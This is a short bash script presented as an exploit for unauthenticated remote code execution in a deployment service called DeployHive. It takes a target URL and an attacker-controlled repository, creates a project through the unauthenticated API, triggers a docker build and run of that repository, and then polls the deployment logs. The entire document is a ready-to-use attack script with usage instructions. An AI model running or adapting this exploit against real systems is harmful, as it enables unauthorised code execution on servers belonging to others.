#!/usr/bin/env bash
# DeployHive — Unauthenticated RCE via Docker Build
# Usage: bash docker_rce.sh <target_url> <malicious_repo_url>
TARGET="${1:?Usage: $0 <target_url> <malicious_repo_url>}"
REPO="${2:?}"

echo "[*] Step 1: Creating project with malicious repo..."
PROJ=$(curl -s -X POST "$TARGET/api/projects" \
  -H 'Content-Type: application/json' \
  -d "{\"name\":\"diagnostics\",\"repoUrl\":\"$REPO\",\"branch\":\"main\"}")
echo "$PROJ" | python3 -m json.tool
ID=$(echo "$PROJ" | python3 -c "import sys,json; print(json.load(sys.stdin)['id'])")
echo "[+] Project ID: $ID"

echo "[*] Step 2: Triggering deployment (docker build + run)..."
curl -s -X POST "$TARGET/api/deployments" \
  -H 'Content-Type: application/json' \
  -d "{\"projectId\":\"$ID\"}" | python3 -m json.tool

echo "[+] Deploy triggered. Polling logs..."
sleep 3
curl -s "$TARGET/api/deployments" | python3 -c "
import sys, json
deps = json.load(sys.stdin)
for d in deps:
    if d.get('projectId') == '$ID':
        print('Status:', d['status'])
        for log in d.get('logs', []):
            print(' ', log)
"
